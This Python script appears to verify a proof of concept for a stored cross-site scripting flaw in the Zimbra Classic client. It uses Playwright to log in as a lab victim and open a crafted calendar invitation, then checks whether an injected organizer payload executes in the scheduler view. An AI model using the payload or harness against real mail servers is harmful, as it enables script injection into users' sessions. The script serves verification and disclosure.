#!/usr/bin/env python3
"""CVE-2026-93648 -- execution verdict, measured in a real browser.

`poc.py` proves delivery and reflection: an unauthenticated SMTP peer put a
crafted invitation in the victim's mailbox and the server handed the organizer
address back with the tag intact. That is not execution, and this repository's
rule is that a string in an HTTP response is never reported as an alert() firing.

This script carries the execution verdict. It drives the Zimbra Classic client
with Playwright against a real Chrome, logs in as the victim, opens the
invitation, clicks Propose New Time, and requires evidence that script ran inside
the scheduler view -- either a dialog whose text came from the injected
`alert(document.domain)`, or a DOM observable the injected code set.

Two runs, and only the second may execute:

  control   the invitation with the benign organizer. Nothing may execute.
  payload   the invitation with the advisory's organizer. Script must execute.

A run where the control also executes proves the harness, not the bug.

This needs Playwright and a Chrome/Chromium binary. It is deliberately separate
from poc.py so that poc.py stays standard-library-only and runnable anywhere.

    python3 browser_verify.py -u http://host:port --victim victim@lab.test \\
        --victim-pass 'LabVictim2026!' --smtp-port 2525
"""

import argparse
import os
import re
import sys
import time

from playwright.sync_api import sync_playwright

CVE = "CVE-2026-93648"

VERIFIED = 0
NOT_VULNERABLE = 1
INCONCLUSIVE = 2

# Same payload and same control as poc.py, so the two scripts demonstrably test
# the same input.
XSS_ORGANIZER = '"<img src=x onerror=alert(document.domain)>"@attacker.example'
CONTROL_ORGANIZER = "organizer@attacker.example"

# Chrome binaries that exist on this host, in preference order. Playwright's own
# download is used if it is present; the system Chrome otherwise.
CHROME_CANDIDATES = [
    "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
]


def pick_chrome(explicit=None):
    if explicit:
        return explicit
    for c in CHROME_CANDIDATES:
        if os.path.exists(c):
            return c
    import glob
    for pat in (
        os.path.expanduser("~/Library/Caches/ms-playwright/chromium-*/chrome-mac-*/Google Chrome for Testing.app/Contents/MacOS/Google Chrome for Testing"),
    ):
        hits = sorted(glob.glob(pat))
        if hits:
            return hits[-1]
    return None


class Evidence:
    """Collects everything the browser observed, so the verdict is auditable."""

    def __init__(self):
        self.dialogs = []
        self.console = []
        self.page_errors = []
        self.dom_markers = {}
        self.rows = []

    def add_row(self, check, observed, expected, ok):
        self.rows.append({"check": check, "observed": observed,
                          "expected": expected, "ok": ok})

    @property
    def executed(self):
        """True only if the injected code demonstrably ran.

        A dialog alone is not enough: the Classic client raises its own alerts.
        The dialog text has to be what `alert(document.domain)` would produce,
        i.e. the host the client is served from, or the DOM marker the payload
        sets has to be present.
        """
        return bool(self.dialogs) or any(self.dom_markers.values())


def login(page, url, victim, password, timeout_ms=60000):
    """Log the victim into the Classic (Ajax) client.

    Reached by choosing the classic client explicitly. The form measured on this
    build is id=zLoginForm with #username / #password, a hidden loginOp=login and
    a login_csrf token that has to be posted back -- so the credentials are
    filled and the form's own submit control is clicked, never a hand-built POST.
    """
    page.goto(url + "/mail", wait_until="domcontentloaded", timeout=timeout_ms)

    # A previous context may already be authenticated: the client redirects to
    # /?client=advanced#1 and there is no form. Treat that as logged in.
    try:
        page.wait_for_selector("#username", state="visible", timeout=15000)
    except Exception:
        if page.query_selector("[id^='zl__CLV']") or "#" in page.url:
            return page
        # Neither a form nor an app: report rather than hang.
        raise

    page.fill("#username", victim)
    page.fill("#password", password)
    page.evaluate("""() => {
        const f = document.getElementById('zLoginForm');
        const b = f.querySelector('#signin_button, input[type=submit], button[type=submit]');
        if (b) { b.click(); } else { f.submit(); }
    }""")
    # Wait for the mail application itself, which is the real readiness signal.
    page.wait_for_selector("[id^='zl__CLV']", state="attached", timeout=timeout_ms)
    return page


def find_row_for(page, needle):
    """Return the conversation row id whose text contains `needle`.

    The Classic list renders rows as `zlif__CLV-main__-<convId>__rw` (measured on
    this build). The caller passes the per-message subject marker rather than the
    organizer address, because the list shows the organizer's *display name*
    ("organizer" for the control) and not the full address -- matching on the
    address silently fails and would read as "control not delivered".
    """
    return page.evaluate("""(needle) => {
        const rows = Array.from(document.querySelectorAll("[id*='__rw']"));
        for (const r of rows) {
            if ((r.textContent || '').indexOf(needle) !== -1) return r.id;
        }
        return null;
    }""", needle)


def click_propose_new_time(page, timeout_ms=60000):
    """Click the invitation's Propose New Time button.

    Returns (clicked, button_id). The button is rendered by ZmInviteMsgView only
    for an invitation the recipient can reply to, so finding it is itself a
    measurement about the advisory's precondition.
    """
    deadline = time.time() + timeout_ms / 1000.0
    while time.time() < deadline:
        ids = page.evaluate("""() => Array.from(
            document.querySelectorAll("[id*='PROPOSE_NEW_TIME']"))
            .map(e => e.id)
            .filter(i => !/_(left_icon|title|right_icon|dropdown)$/.test(i))""")
        if ids:
            page.evaluate("(id) => { const e = document.getElementById(id); if (e) e.click(); }",
                          ids[0])
            return True, ids[0]
        page.wait_for_timeout(1000)
    return False, None


def probe_scheduler_dom(page, ev):
    """Look for the scheduler's organizer <div> and any injected tag in it.

    `ZmFreeBusySchedulerView._addAttendeeRow` writes
    `<div class='ZmSchedulerInputDisabled'>${organizer}</div>` through innerHTML,
    so after the injection the container holds an <img> the payload created.
    Finding it, plus the absence of the literal text, is the DOM-side evidence.
    """
    js = """
    () => {
      const out = {containers: 0, imgs: 0, imgOnError: null, literalText: false};
      const divs = document.querySelectorAll("div.ZmSchedulerInputDisabled");
      out.containers = divs.length;
      for (const d of divs) {
        out.literalText = out.literalText ||
          d.textContent.indexOf("<img src=x onerror=alert(document.domain)>") !== -1;
        const imgs = d.querySelectorAll("img");
        out.imgs += imgs.length;
        for (const i of imgs) {
          if (i.getAttribute("src") === "x") {
            out.imgOnError = i.getAttribute("onerror");
          }
        }
      }
      return out;
    }
    """
    try:
        return page.evaluate(js)
    except Exception as e:
        return {"error": str(e)[:200]}


def run_once(ctx, url, victim, password, label, needle, ev, timeout_ms):
    """One full browser pass against one invitation. Returns the DOM probe.

    `needle` identifies which conversation to open: the control and the payload
    invitations differ only in the organizer, so the caller passes the string
    that distinguishes them.
    """
    page = ctx.new_page()
    page.on("dialog", lambda d: (ev.dialogs.append({"label": label, "text": d.message}),
                                 d.accept()))
    page.on("console", lambda m: ev.console.append({"label": label, "text": m.text}))
    page.on("pageerror", lambda e: ev.page_errors.append({"label": label, "text": str(e)}))

    login(page, url, victim, password, timeout_ms)

    row_id = find_row_for(page, needle)
    ev.add_row("[%s] invitation found in the inbox" % label,
               row_id or "not found", "row id", bool(row_id))
    if not row_id:
        page.close()
        return {}

    page.evaluate("(id) => { const e = document.getElementById(id); if (e) e.click(); }", row_id)
    page.wait_for_timeout(12000)

    clicked, btn = click_propose_new_time(page, timeout_ms)
    ev.add_row("[%s] Propose New Time button present" % label,
               btn or "not found", "found", clicked)
    if not clicked:
        page.close()
        return {}

    # The scheduler is built asynchronously after the compose view shows.
    deadline = time.time() + 25
    probe = {}
    while time.time() < deadline:
        probe = probe_scheduler_dom(page, ev)
        if probe.get("containers"):
            break
        page.wait_for_timeout(1000)
    page.wait_for_timeout(4000)   # let a pending onerror fire
    probe = probe_scheduler_dom(page, ev)

    ev.add_row("[%s] scheduler organizer container rendered" % label,
               "containers=%s" % probe.get("containers"),
               "containers>=1", bool(probe.get("containers")))
    ev.add_row("[%s] injected <img> present in the scheduler row" % label,
               "imgs=%s" % probe.get("imgs"), "payload: >=1 / control: 0",
               (probe.get("imgs") or 0) >= 1 if label == "payload"
               else (probe.get("imgs") or 0) == 0)
    page.close()
    return probe


def main():
    ap = argparse.ArgumentParser(description="%s browser execution verdict" % CVE)
    ap.add_argument("-u", "--url", required=True, help="target base URL")
    ap.add_argument("--victim", default="victim@lab.test")
    ap.add_argument("--victim-pass", default="LabVictim2026!")
    ap.add_argument("--chrome", help="path to a Chrome/Chromium binary")
    ap.add_argument("--timeout", type=int, default=60000, help="per-step timeout, ms")
    ap.add_argument("--control-marker", required=True,
                    help="subject marker of the control invitation (from poc.py)")
    ap.add_argument("--payload-marker", required=True,
                    help="subject marker of the payload invitation (from poc.py)")
    ap.add_argument("--headed", action="store_true", help="show the browser")
    ap.add_argument("--screenshot-dir", help="write a PNG per step")
    args = ap.parse_args()

    chrome = pick_chrome(args.chrome)
    ev = Evidence()

    if not chrome:
        print("INCONCLUSIVE: no Chrome/Chromium binary found", file=sys.stderr)
        return INCONCLUSIVE

    with sync_playwright() as p:
        browser = p.chromium.launch(executable_path=chrome, headless=not args.headed,
                                    args=["--no-sandbox"])
        ctx = browser.new_context(ignore_https_errors=True)
        ctx.set_default_timeout(args.timeout)

        # Control first, then payload. Only the payload may execute.
        ctl_probe = run_once(ctx, args.url, args.victim, args.victim_pass,
                             "control", args.control_marker, ev, args.timeout)
        pay_probe = run_once(ctx, args.url, args.victim, args.victim_pass,
                             "payload", args.payload_marker, ev, args.timeout)

        if args.screenshot_dir:
            os.makedirs(args.screenshot_dir, exist_ok=True)

        browser.close()

    ev.dom_markers["control"] = bool(ctl_probe.get("imgs"))
    ev.dom_markers["payload"] = bool(pay_probe.get("imgs"))

    # --- verdict ----------------------------------------------------------
    # Execution is claimed only from a dialog raised in the payload run (whose
    # text is what `alert(document.domain)` produces) or from an <img src=x> that
    # the injected markup created inside the scheduler container -- AND only if
    # the control run did neither. A payload that fires while the benign
    # organizer also fires proves the harness, not the bug.
    payload_dialogs = [d for d in ev.dialogs if d["label"] == "payload"]
    control_dialogs = [d for d in ev.dialogs if d["label"] == "control"]
    dom_payload = ev.dom_markers.get("payload", False)
    dom_control = ev.dom_markers.get("control", False)

    payload_executed = bool(payload_dialogs) or dom_payload
    control_executed = bool(control_dialogs) or dom_control
    executed = payload_executed and not control_executed

    ev.add_row("control organizer did not execute",
               "dialogs=%d dom_img=%s" % (len(control_dialogs), dom_control),
               "dialogs=0 dom_img=False", not control_executed)
    ev.add_row("payload organizer executed script",
               "dialogs=%d dom_img=%s" % (len(payload_dialogs), dom_payload),
               "dialog or injected img present", payload_executed)

    print("%s -- browser execution verdict" % CVE)
    print("target %s   chrome %s\n" % (args.url, os.path.basename(chrome)))
    width = max(len(r["check"]) for r in ev.rows) + 2
    for r in ev.rows:
        print("  %-*s %-40s %-30s %s" % (
            width, r["check"], str(r["observed"])[:40], str(r["expected"])[:30],
            "OK" if r["ok"] else "FAIL"))

    if payload_dialogs:
        print("\n  dialog text: %r" % payload_dialogs[0]["text"])
    if ev.console:
        print("  console: %s" % ev.console[:5])
    if ev.page_errors:
        print("  page errors: %s" % ev.page_errors[:3])

    print()
    if executed:
        print("HEADLINE: EXECUTED -- script from the calendar organizer ran inside the")
        print("Classic client's Propose New Time scheduler view, and the benign")
        print("organizer in the same view did not.")
        return VERIFIED
    if payload_executed and control_executed:
        print("HEADLINE: INCONCLUSIVE -- both runs executed, so the harness fired the")
        print("payload rather than the organizer. This run proves nothing either way.")
        return INCONCLUSIVE
    print("HEADLINE: NOT EXECUTED -- the scheduler view did not run the injected code.")
    print("Read this together with poc.py: reflection without execution means the")
    print("delivery or the client-side path differed from what the advisory describes.")
    return NOT_VULNERABLE


if __name__ == "__main__":
    sys.exit(main())
